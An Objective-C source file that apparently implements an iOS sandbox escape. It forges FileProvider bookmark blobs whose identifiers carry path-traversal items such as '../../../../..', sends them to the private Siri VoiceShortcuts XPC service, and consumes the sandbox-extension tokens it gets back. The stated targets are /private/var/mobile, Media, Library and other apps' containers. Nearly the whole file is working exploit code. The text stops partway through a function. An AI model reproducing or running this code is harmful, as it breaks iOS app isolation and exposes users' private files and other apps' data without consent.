//
//  WQHotd0gBridge.m
//  M7C10
//
//  Adapted from lostfnm/hotd0g (https://github.com/lostfnm/hotd0g),
//  rooootdev/blobswap (https://github.com/rooootdev/blobswap), and
//  YangJiiii/blobswap (https://github.com/YangJiiii/blobswap),
//  with byte-exact bookmark serialization (BMRead32/BMEmit/RebuildWithKey),
//  multi-source FileProvider carrier discovery, negative caching, and diagnostics.
//
//  GPL-3.0-or-later.
//

#import "WQHotd0gBridge.h"
#import "WQAccess.h"

#import <TargetConditionals.h>
#import <dirent.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <unistd.h>

extern int64_t sandbox_extension_consume(const char *token);

typedef struct __SecTask *WQHDTaskRef;
extern WQHDTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(WQHDTaskRef task, CFStringRef entitlement, CFErrorRef *error);

@interface NSXPCConnection (WQHotd0g)
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
- (void)setRemoteObjectInterface:(id)remoteInterface;
- (void)setInterruptionHandler:(void (^)(void))handler;
- (void)setInvalidationHandler:(void (^)(void))handler;
- (void)resume;
- (void)invalidate;
- (id)remoteObjectProxyWithErrorHandler:(void (^)(NSError *error))handler;
@end

@interface NSXPCInterface (WQHotd0g)
+ (id)interfaceWithProtocol:(Protocol *)protocol;
- (void)setClasses:(NSSet<Class> *)classes forSelector:(SEL)sel argumentIndex:(NSUInteger)arg ofReply:(BOOL)ofReply;
- (NSSet<Class> *)classesForSelector:(SEL)sel argumentIndex:(NSUInteger)arg ofReply:(BOOL)ofReply;
@end

@protocol WQHotd0gVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(id wrapper, NSData *bookmark, NSError *error))completion;
@end

static NSString *wq_hd_norm(NSString *path)
{
    NSString *std = path.stringByStandardizingPath ?: @"";
    if ([std isEqualToString:@"/var"] || [std hasPrefix:@"/var/"]) {
        return [@"/private" stringByAppendingString:std];
    }
    return std;
}

static atomic_int gHDAtomicStatus = 0; // 0 = unknown, 1 = active, -1 = last probe failed

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

static NSLock *gHDLock = nil;
static id gHDConn = nil;
static id<WQHotd0gVoiceShortcuts> gHDProxy = nil;
static NSMutableSet<NSString *> *gHDGrantedPaths = nil;
static NSMutableSet<NSString *> *gHDFailedPaths = nil;
static NSMutableDictionary<NSString *, NSNumber *> *gHDKnownInodes = nil;
static NSData *gHDCarrierBM = nil;
static NSString *gHDCarrierBlob = nil;
static NSString *gHDStatusSummary = nil;
static CFAbsoluteTime gHDLastFailureAt = 0;
static BOOL gHDTriedRootScan = NO;

static void wq_hd_init_state(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gHDLock = [NSLock new];
        gHDGrantedPaths = [NSMutableSet new];
        gHDFailedPaths = [NSMutableSet new];
        gHDKnownInodes = [NSMutableDictionary new];
    });
}

static void wq_hd_set_status(NSString *summary)
{
    wq_hd_init_state();
    [gHDLock lock];
    gHDStatusSummary = [summary copy];
    [gHDLock unlock];
}

static BOOL wq_hd_is_supported_path(NSString *canonical)
{
    return [canonical isEqualToString:@"/private/var/mobile"]
        || [canonical isEqualToString:@"/private/var/mobile/Containers"]
        || [canonical hasPrefix:@"/private/var/mobile/Containers/"]
        || [canonical isEqualToString:@"/private/var/mobile/Media"]
        || [canonical hasPrefix:@"/private/var/mobile/Media/"]
        || [canonical isEqualToString:@"/private/var/mobile/Library"]
        || [canonical hasPrefix:@"/private/var/mobile/Library/"];
}

static void wq_hd_load_frameworks(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        const char *paths[] = {
            "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
            "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
            "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
            "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
            "/System/Library/Frameworks/FileProvider.framework/FileProvider",
        };
        for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
            (void)dlopen(paths[i], RTLD_NOW);
        }
    });
}

static int wq_hd_mach_lookup_status(const char *service)
{
    typedef int (*sb_check_fn)(pid_t, const char *, int, ...);
    static sb_check_fn fn = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        fn = (sb_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check");
    });
    if (!fn) return -1;
    // SANDBOX_FILTER_GLOBAL_NAME = 2 (no extra flags so Darwin never returns EINVAL)
    return fn(getpid(), "mach-lookup", 2, service);
}

static BOOL wq_hd_bool_entitlement(CFStringRef key)
{
    WQHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return NO;
    CFTypeRef val = SecTaskCopyValueForEntitlement(task, key, NULL);
    CFRelease(task);
    if (!val) return NO;
    BOOL ok = (CFGetTypeID(val) == CFBooleanGetTypeID()) && CFBooleanGetValue((CFBooleanRef)val);
    CFRelease(val);
    return ok;
}

static BOOL wq_hd_probe_connection(BOOL useLocalProtocol,
                                   NSData *selfBM,
                                   id _Nullable *outConn,
                                   id<WQHotd0gVoiceShortcuts> _Nullable *outProxy,
                                   NSString *_Nullable *outError,
                                   NSInteger *outCode)
{
    Class connCls = NSClassFromString(@"NSXPCConnection");
    Class ifaceCls = NSClassFromString(@"NSXPCInterface");
    if (!connCls || !ifaceCls) {
        if (outError) *outError = @"NSXPCConnection unavailable";
        return NO;
    }

    id conn = [[connCls alloc] initWithMachServiceName:@"com.apple.siri.VoiceShortcuts.xpc" options:0];
    if (!conn) {
        if (outError) *outError = @"initWithMachServiceName returned nil";
        return NO;
    }

    Protocol *realProto = useLocalProtocol ? nil : NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    id iface = [ifaceCls interfaceWithProtocol:realProto ?: @protocol(WQHotd0gVoiceShortcuts)];
    if (!realProto) {
        Class wrapperCls = NSClassFromString(@"FPSandboxingURLWrapper");
        SEL resolveSel = @selector(resolveBookmarkData:completion:);
        if (wrapperCls) {
            NSSet *existing = [iface classesForSelector:resolveSel argumentIndex:0 ofReply:YES];
            NSMutableSet *allowed = existing ? [existing mutableCopy] : [NSMutableSet set];
            [allowed addObject:wrapperCls];
            [iface setClasses:allowed forSelector:resolveSel argumentIndex:0 ofReply:YES];
        }
        if (!useLocalProtocol) {
            wq_log(@"hotd0g: VCVoiceShortcutManagerXPCInterface absent; using local protocol");
        }
    }

    [conn setRemoteObjectInterface:iface];
    __weak id weakConn = conn;
    [conn setInterruptionHandler:^{
        wq_log(@"hotd0g: VoiceShortcuts XPC interrupted");
    }];
    [conn setInvalidationHandler:^{
        id strongConn = weakConn;
        [gHDLock lock];
        if (!strongConn || gHDConn == strongConn) {
            gHDProxy = nil;
            gHDConn = nil;
        }
        [gHDLock unlock];
        wq_log(@"hotd0g: VoiceShortcuts XPC invalidated");
    }];
    [conn resume];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    __block NSError *xpcErr = nil;
    id<WQHotd0gVoiceShortcuts> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
        xpcErr = err;
        dispatch_semaphore_signal(sem);
    }];
    // Probe resolveBookmarkData:completion: directly (skip getVoiceShortcutsWithCompletion:,
    // which siriactionsd may gate/interrupt on unentitled or iOS 27 builds).
    [proxy resolveBookmarkData:selfBM completion:^(id __unused wrapper, NSData * __unused replyBM, NSError *error) {
        replied = YES;
        if (error && !xpcErr) xpcErr = error;
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5000 * NSEC_PER_MSEC))) != 0;
    if (timedOut || !replied || xpcErr) {
        if (outCode) *outCode = xpcErr ? xpcErr.code : (timedOut ? -1001 : -1);
        NSString *msg = timedOut
            ? @"VoiceShortcuts XPC timed out (5s)"
            : (xpcErr ? [NSString stringWithFormat:@"%@ (%ld)", xpcErr.domain, (long)xpcErr.code]
                      : @"VoiceShortcuts XPC did not reply");
        @try { [conn invalidate]; } @catch (NSException * __unused ex) {}
        if (outError) *outError = msg;
        return NO;
    }

    if (outConn) *outConn = conn;
    if (outProxy) *outProxy = proxy;
    return YES;
}

static BOOL wq_hd_connect(NSString *_Nullable *outError)
{
    wq_hd_init_state();
    [gHDLock lock];
    if (gHDProxy && gHDConn) {
        [gHDLock unlock];
        return YES;
    }
    [gHDLock unlock];

    wq_hd_load_frameworks();
    NSString *tmpPath = NSTemporaryDirectory() ?: NSHomeDirectory();
    NSData *selfBM = tmpPath.length
        ? [[NSURL fileURLWithPath:tmpPath] bookmarkDataWithOptions:0
                                    includingResourceValuesForKeys:nil
                                                     relativeToURL:nil
                                                             error:nil]
        : nil;
    if (!selfBM.length) {
        if (outError) *outError = @"self bookmark failed";
        wq_hd_set_status(@"connect failed: self bookmark failed");
        return NO;
    }

    int machCheck = wq_hd_mach_lookup_status("com.apple.siri.VoiceShortcuts.xpc");
    if (machCheck > 0) {
        wq_log(@"hotd0g: sandbox_check(mach-lookup com.apple.siri.VoiceShortcuts.xpc) = denied (%d)", machCheck);
    }

    id conn = nil;
    id<WQHotd0gVoiceShortcuts> proxy = nil;
    NSString *err = nil;
    NSInteger code = 0;

    BOOL ok = wq_hd_probe_connection(NO, selfBM, &conn, &proxy, &err, &code);
    if (!ok && code == 4097) {
        // Retry once after brief delay (cold daemon spin-up) and once with explicit local protocol.
        usleep(150000);
        ok = wq_hd_probe_connection(NO, selfBM, &conn, &proxy, &err, &code);
        if (!ok && code == 4097) {
            ok = wq_hd_probe_connection(YES, selfBM, &conn, &proxy, &err, &code);
        }
    }

    if (!ok) {
        BOOL hasProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil;
        BOOL hasSiri = wq_hd_bool_entitlement(CFSTR("com.apple.developer.siri"));
        BOOL hasDev = wq_hd_bool_entitlement(CFSTR("get-task-allow"));
        NSString *siriHint = (code == 4097 && !hasSiri && !hasDev) ? @"; missing com.apple.developer.siri entitlement" : @"";
        NSString *msg = [NSString stringWithFormat:@"%@ [sb=%d siri=%d dev=%d proto=%d%@]",
                         err ?: @"VoiceShortcuts XPC failed", machCheck, hasSiri ? 1 : 0, hasDev ? 1 : 0, hasProto ? 1 : 0, siriHint];
        wq_log(@"hotd0g: VoiceShortcuts XPC %@ (bundle=%@)", msg, NSBundle.mainBundle.bundleIdentifier ?: @"?");
        if (outError) *outError = msg;
        wq_hd_set_status([@"connect failed: " stringByAppendingString:msg]);
        return NO;
    }

    [gHDLock lock];
    gHDConn = conn;
    gHDProxy = proxy;
    [gHDLock unlock];
    return YES;
}

static int64_t wq_hd_consume_scope(NSData *scope)
{
    if (!scope.length) return -1;
    NSMutableData *nul = [scope mutableCopy];
    char z = 0;
    [nul appendBytes:&z length:1];
    return sandbox_extension_consume((const char *)nul.bytes);
}

static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope, NSTimeInterval timeout, NSString **outError)
{
    if (!bm.length) {
        if (outError) *outError = @"empty bookmark";
        return NO;
    }
    if (!wq_hd_connect(outError)) return NO;

    id conn = nil;
    id<WQHotd0gVoiceShortcuts> proxy = nil;
    [gHDLock lock];
    conn = gHDConn;
    proxy = gHDProxy;
    [gHDLock unlock];
    if (!conn || !proxy) {
        if (outError) *outError = @"no VoiceShortcuts proxy";
        return NO;
    }

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block NSString *resolved = nil;
    __block NSData *scope = nil;
    __block NSData *promiseScope = nil;
    __block NSData *originalScope = nil;
    __block NSError *resolveError = nil;
    __block NSString *kvcError = nil;

    id callProxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
        resolveError = err;
        dispatch_semaphore_signal(sem);
    }];
    [callProxy resolveBookmarkData:bm completion:^(id wrapper, NSData * __unused replyBM, NSError *error) {
        if (wrapper) {
            @try {
                scope = [wrapper valueForKey:@"scope"];
                resolved = [[wrapper valueForKey:@"url"] path];
                promiseScope = [wrapper valueForKey:@"promiseScope"];
                id origWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
                originalScope = [origWrapper valueForKey:@"scope"];
            } @catch (NSException *ex) {
                kvcError = ex.reason;
            }
        }
        if (error) resolveError = error;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outError) *outError = @"resolveBookmarkData timeout";
        return NO;
    }
    if (promiseScope.length) (void)wq_hd_consume_scope(promiseScope);
    if (originalScope.length) (void)wq_hd_consume_scope(originalScope);
    if (!scope.length && outError && !(*outError).length) {
        *outError = kvcError.length
            ? kvcError
            : (resolveError
                ? [NSString stringWithFormat:@"%@ %ld", resolveError.domain, (long)resolveError.code]
                : @"empty scope token");
    }
    if (outURL) *outURL = resolved;
    if (outScope) *outScope = scope;
    return scope.length > 0;
}

#pragma mark - Exact Bookmark Blob Serializer (from hotd0g Hotd0gShim.m)

static uint32_t wq_bm_read32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t wq_bm_key_offset(NSData *bm, NSUInteger hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = wq_bm_read32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = wq_bm_read32(bm, t + 12, &ok);
        uint32_t count = wq_bm_read32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(bm, e, &ok);
            uint32_t o = wq_bm_read32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

static uint32_t wq_bm_append(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len);
    uint32_t t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t wq_bm_emit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                           NSMutableData *body, NSMutableDictionary *memo,
                           uint32_t leafOldOff, NSData *leafReplacement,
                           uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement) {
        return wq_bm_append(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = wq_bm_read32(src, base, &ok);
    uint32_t type = wq_bm_read32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = wq_bm_read32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(wq_bm_emit(src, hdr, c, body, memo, leafOldOff, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = wq_bm_append(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = wq_bm_append(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

static NSData *_Nullable wq_bm_record_for(NSData *bm, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = wq_bm_key_offset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = wq_bm_read32(bm, base, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

static NSData *_Nullable wq_bm_rebuild_with_key(NSData *src, uint32_t key, NSData *newRec, uint32_t newType)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    uint32_t targetOff = wq_bm_key_offset(src, hdr, key);

    NSMutableArray *tocIDs = [NSMutableArray array];
    NSMutableArray *tocEntries = [NSMutableArray array];
    uint32_t tocOff = wq_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = wq_bm_read32(src, t + 8, &ok);
        uint32_t next = wq_bm_read32(src, t + 12, &ok);
        uint32_t count = wq_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(src, e, &ok);
            uint32_t o = wq_bm_read32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) return nil;
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue];
            uint32_t o = [kv[1] unsignedIntValue];
            uint32_t n = wq_bm_emit(src, hdr, o, body, memo,
                                    newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) return nil;
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffeU;
        uint32_t tid = [tocIDs[i] unsignedIntValue];
        uint32_t next = 0;
        uint32_t v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

static BOOL wq_hd_parse_fp_blob(NSString *fpid, NSString **outBlob)
{
    if (![fpid hasPrefix:@"fp:/"]) return NO;
    NSRange provRange = [fpid rangeOfString:@"/com." options:0 range:NSMakeRange(4, fpid.length - 4)];
    if (provRange.location != NSNotFound && provRange.location > 4) {
        NSString *blob = [fpid substringWithRange:NSMakeRange(4, provRange.location - 4)];
        if (blob.length > 0) {
            if (outBlob) *outBlob = blob;
            return YES;
        }
    }
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4 && [parts[1] length] > 0) {
        if (outBlob) *outBlob = parts[1];
        return YES;
    }
    return NO;
}

static BOOL wq_hd_extract_carrier(NSString *path, NSData **outBM, NSString **outBlob, NSError **outError)
{
    NSError *err = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                        includingResourceValuesForKeys:nil
                                                         relativeToURL:nil
                                                                 error:&err];
    if (!bm.length) {
        if (outError) *outError = err;
        return NO;
    }
    NSData *rec = wq_bm_record_for(bm, 0x2070);
    NSString *fpid = rec.length ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    if (wq_hd_parse_fp_blob(fpid, outBlob)) {
        if (outBM) *outBM = bm;
        return YES;
    }
    return NO;
}

static BOOL wq_hd_scan_carrier_dir(NSString *dirPath, NSUInteger maxDepth, NSData **outBM, NSString **outBlob)
{
    if (wq_hd_extract_carrier(dirPath, outBM, outBlob, NULL)) return YES;
    if (maxDepth == 0) return NO;
    NSArray<NSString *> *entries = [NSFileManager.defaultManager contentsOfDirectoryAtPath:dirPath error:nil];
    NSUInteger checked = 0;
    for (NSString *entry in entries) {
        if ([entry hasPrefix:@"."]) continue;
        NSString *child = [dirPath stringByAppendingPathComponent:entry];
        if (wq_hd_extract_carrier(child, outBM, outBlob, NULL)) return YES;
        if (maxDepth > 1 && wq_hd_scan_carrier_dir(child, maxDepth - 1, outBM, outBlob)) return YES;
        if (++checked >= 16) break;
    }
    return NO;
}

static BOOL wq_hd_ensure_carrier(NSData **outBM, NSString **outBlob, NSString **outReason)
{
    wq_hd_init_state();
    [gHDLock lock];
    if (gHDCarrierBM && gHDCarrierBlob) {
        if (outBM) *outBM = gHDCarrierBM;
        if (outBlob) *outBlob = gHDCarrierBlob;
        [gHDLock unlock];
        return YES;
    }
    [gHDLock unlock];

    NSString *docs = @"/private/var/mobile/Library/Mobile Documents";
    NSData *bm = nil;
    NSString *blob = nil;
    NSString *source = nil;
    NSError *docsBMErr = nil;
    NSString *docsResolveErr = nil;

    NSData *docsBM = [[NSURL fileURLWithPath:docs] bookmarkDataWithOptions:0
                                            includingResourceValuesForKeys:nil
                                                             relativeToURL:nil
                                                                     error:&docsBMErr];
    if (docsBM.length) {
        NSData *rec = wq_bm_record_for(docsBM, 0x2070);
        NSString *fpid = rec.length ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        if (wq_hd_parse_fp_blob(fpid, &blob)) {
            bm = docsBM;
            source = @"Mobile Documents";
        }
        NSData *docsScope = nil;
        if (wq_hd_resolve_bookmark(docsBM, NULL, &docsScope, 4.0, &docsResolveErr)) {
            (void)wq_hd_consume_scope(docsScope);
        }
    }

    NSError *cloudErr = nil;
    if (!bm) {
        NSString *cloudDocs = [docs stringByAppendingPathComponent:@"com~apple~CloudDocs"];
        if (wq_hd_extract_carrier(cloudDocs, &bm, &blob, &cloudErr)) {
            source = @"com~apple~CloudDocs";
        } else if (wq_hd_scan_carrier_dir(docs, 2, &bm, &blob)) {
            source = @"Mobile Documents child";
        }
    }

    // Secondary carrier discovery if iCloud Drive is disabled: check LocalStorage / FileProvider App Groups
    if (!bm) {
        NSString *agRoot = @"/private/var/mobile/Containers/Shared/AppGroup";
        NSArray<NSString *> *groups = [NSFileManager.defaultManager contentsOfDirectoryAtPath:agRoot error:nil];
        if (!groups.count && wq_grant(agRoot)) {
            groups = [NSFileManager.defaultManager contentsOfDirectoryAtPath:agRoot error:nil];
        }
        for (NSString *uuid in groups) {
            NSString *gdir = [agRoot stringByAppendingPathComponent:uuid];
            NSString *fps = [gdir stringByAppendingPathComponent:@"File Provider Storage"];
            struct stat st = {0};
            if (lstat(fps.fileSystemRepresentation, &st) != 0) {
                (void)wq_grant(gdir);
                if (lstat(fps.fileSystemRepresentation, &st) != 0) continue;
            }
            if (wq_hd_scan_carrier_dir(fps, 2, &bm, &blob)) {
                source = @"File Provider Storage";
                break;
            }
        }
    }

    if (!bm || !blob.length) {
        NSString *reason = [NSString stringWithFormat:@"no FileProvider carrier (docsBM=%@/%ld, docsResolve=%@, cloudDocs=%@/%ld)",
                            docsBMErr ? docsBMErr.domain : @"ok", (long)(docsBMErr ? docsBMErr.code : 0),
                            docsResolveErr ?: @"ok",
                            cloudErr ? cloudErr.domain : @"no-0x2070", (long)(cloudErr ? cloudErr.code : 0)];
        wq_log(@"hotd0g: %@", reason);
        wq_hd_set_status(reason);
        if (outReason) *outReason = reason;
        return NO;
    }

    [gHDLock lock];
    gHDCarrierBM = bm;
    gHDCarrierBlob = blob;
    if (outBM) *outBM = gHDCarrierBM;
    if (outBlob) *outBlob = gHDCarrierBlob;
    [gHDLock unlock];
    wq_hd_set_status([NSString stringWithFormat:@"active (%@)", source ?: @"carrier"]);
    wq_log(@"hotd0g: acquired carrier via %@", source ?: @"FileProvider");
    return YES;
}

static BOOL wq_hd_probe_provider(NSString *provider, NSString *domain, NSString *item,
                                 NSString *_Nullable *outResolved, NSString *_Nullable *outErr)
{
    NSData *bm = nil;
    NSString *blob = nil;
    if (!wq_hd_ensure_carrier(&bm, &blob, outErr)) return NO;

    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain ?: @"", item];
    NSData *forged = wq_bm_rebuild_with_key(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged.length) {
        if (outErr) *outErr = @"bookmark rebuild failed";
        return NO;
    }

    NSString *url = nil;
    NSData *scope = nil;
    if (!wq_hd_resolve_bookmark(forged, &url, &scope, 4.0, outErr)) {
        return NO;
    }
    if (wq_hd_consume_scope(scope) < 0) {
        if (outErr) *outErr = @"sandbox_extension_consume failed";
        return NO;
    }
    if (outResolved) *outResolved = wq_hd_norm(url ?: @"");
    return YES;
}

static BOOL wq_hd_verify_openable(NSString *canonical)
{
    const char *p = canonical.fileSystemRepresentation;
    if (!p) return NO;
    struct stat st = {0};
    if (lstat(p, &st) != 0) return NO;
    if (S_ISDIR(st.st_mode)) {
        DIR *d = opendir(p);
        if (!d) return NO;
        closedir(d);
        return YES;
    }
    int fd = open(p, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

static BOOL wq_hd_try_plain_bookmark(NSString *canonical, NSString **outErr)
{
    NSError *err = nil;
    NSData *bm = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                            includingResourceValuesForKeys:nil
                                                             relativeToURL:nil
                                                                     error:&err];
    if (!bm.length) {
        if (outErr) *outErr = err ? [NSString stringWithFormat:@"bm %@ %ld", err.domain, (long)err.code] : @"bm nil";
        return NO;
    }
    NSData *scope = nil;
    if (!wq_hd_resolve_bookmark(bm, NULL, &scope, 4.0, outErr)) return NO;
    if (wq_hd_consume_scope(scope) < 0) {
        if (outErr) *outErr = @"consume failed";
        return NO;
    }
    BOOL openable = wq_hd_verify_openable(canonical);
    if (!openable && outErr) *outErr = [NSString stringWithFormat:@"still denied (%s)", strerror(errno)];
    return openable;
}

static BOOL wq_hd_try_photos_route(NSString *canonical, NSString **outErr)
{
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *libraryRoot = @"/private/var/mobile/Library";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *item = nil;

    if ([canonical isEqualToString:@"/private/var/mobile"]) {
        item = @"../../../../..";
    } else if ([canonical isEqualToString:mediaRoot]) {
        item = @"../../../../../Media";
    } else if ([canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../../Media" stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical isEqualToString:libraryRoot]) {
        item = @"../../../../../Library";
    } else if ([canonical hasPrefix:[libraryRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../../Library" stringByAppendingString:[canonical substringFromIndex:libraryRoot.length]];
    } else if ([canonical isEqualToString:containersRoot]) {
        item = @"../../../..";
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return NO;
    }

    NSString *resolved = nil;
    if (!wq_hd_probe_provider(@"com.apple.mobileslideshow.PhotosFileProvider", @"", item, &resolved, outErr)) {
        return NO;
    }
    BOOL openable = wq_hd_verify_openable(canonical);
